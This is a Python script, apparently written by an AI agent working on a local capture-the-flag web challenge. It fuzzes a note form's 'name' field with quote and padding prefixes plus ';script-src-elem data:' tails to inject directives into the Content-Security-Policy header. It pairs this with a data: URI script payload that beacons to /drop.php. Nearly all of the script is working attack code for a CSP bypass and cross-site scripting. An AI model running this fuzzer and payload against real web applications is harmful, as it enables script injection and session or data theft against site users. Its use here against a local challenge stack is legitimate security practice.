#!/usr/bin/env python3
from __future__ import annotations

import collections
import http.client
import json
import os
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
BASE = "http://127.0.0.1:28080"
CONTAINER = "xdd-codex08-local"
JSON_OUT = ROOT / "69_directive_injection_header_oracle.json"
TEXT_OUT = ROOT / "69_directive_injection_header_oracle.out"
TARGET = "script-src-elem data:"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=5) as res:
            try:
                body = res.read(400_000)
            except http.client.IncompleteRead as e:
                body = e.partial or b""
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(400_000)
    except Exception as e:
        return 0, {"X-Codex-Error": type(e).__name__ + ":" + str(e)}, b""


def start_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    env = os.environ.copy()
    env["APP_PORT"] = "28080"
    env["REVIEW_PORT"] = "28081"
    p = subprocess.run(
        ["bash", str(ROOT / "02_build_run_local_stack.sh")],
        cwd=str(CHAL_ROOT),
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=90,
    )
    if p.returncode != 0:
        raise RuntimeError(f"stack start failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(50):
        status, _headers, _body = req("/")
        if status == 200:
            return
        time.sleep(0.1)
    raise RuntimeError("local stack did not respond")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex69") -> str | None:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, _body = req(
        "/draft.php",
        body,
        {"Content-Type": "application/x-www-form-urlencoded"},
    )
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        return None
    return loc


def nonce_from_csp(csp: str) -> str | None:
    m = re.search(r"script-src 'nonce-([^']*)'", csp)
    return m.group(1) if m else None


def build_cases() -> list[tuple[str, bytes]]:
    tails = [
        ("data_spaced", b"A; script-src-elem data:; x"),
        ("data_compact", b"A;script-src-elem data:;x"),
        ("data_self", b"A; script-src-elem data: 'self'; x"),
        ("data_padded32", b"A; script-src-elem data:; x".ljust(32, b"Z")),
        ("data_padded64", b"A; script-src-elem data:; x".ljust(64, b"Z")),
    ]
    cases: list[tuple[str, bytes]] = []
    for q in range(0, 49):
        for pad in [0, 1, 2, 3, 4, 5, 6, 7, 8, 12, 16, 24, 32, 48, 64]:
            for tname, tail in tails:
                name = b"'" * q + b"P" * pad + tail
                if len(name) <= 520:
                    cases.append((f"q{q:02d}_p{pad:02d}_{tname}", name))
    return cases


def main() -> int:
    start_stack()
    try:
        cases = build_cases()
        results = []
        data_script = (
            "<script src=\"data:text/javascript,"
            "new%20Image().src='/drop.php?slot=codex69-hit'%2bDate.now()\"></script>"
        )
        for idx, (label, name) in enumerate(cases):
            loc = create_note(name, b"", slot=f"codex69-{idx}")
            if not loc:
                results.append({"label": label, "draft_failed": True, "name_len": len(name)})
                continue
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": data_script}))
            csp = headers.get("Content-Security-Policy", "")
            nonce = nonce_from_csp(csp)
            hit = TARGET in csp or "script-src-elem" in csp or "data:" in (nonce or "")
            normal_nonce = bool(nonce and re.fullmatch(r"[0-9a-f]{32}", nonce))
            results.append(
                {
                    "label": label,
                    "status": status,
                    "name_len": len(name),
                    "body_len": len(body),
                    "csp": csp,
                    "nonce": nonce,
                    "normal_nonce": normal_nonce,
                    "target_in_csp": TARGET in csp,
                    "interesting": hit or status != 200 or not normal_nonce,
                    "error": headers.get("X-Codex-Error"),
                }
            )
    finally:
        stop_stack()

    status_counts = collections.Counter(str(r.get("status")) for r in results)
    interesting = [r for r in results if r.get("interesting")]
    summary = {
        "base": BASE,
        "target": TARGET,
        "case_count": len(results),
        "status_counts": dict(status_counts),
        "interesting_count": len(interesting),
        "target_hit_count": sum(1 for r in results if r.get("target_in_csp")),
        "interesting": interesting[:200],
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# directive injection header oracle",
        f"case_count={len(results)} status_counts={dict(status_counts)} "
        f"interesting_count={len(interesting)} target_hit_count={summary['target_hit_count']}",
    ]
    for r in interesting[:60]:
        lines.append(
            f"{r['label']}: status={r.get('status')} name_len={r.get('name_len')} "
            f"nonce={r.get('nonce')!r} target={r.get('target_in_csp')} err={r.get('error')}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
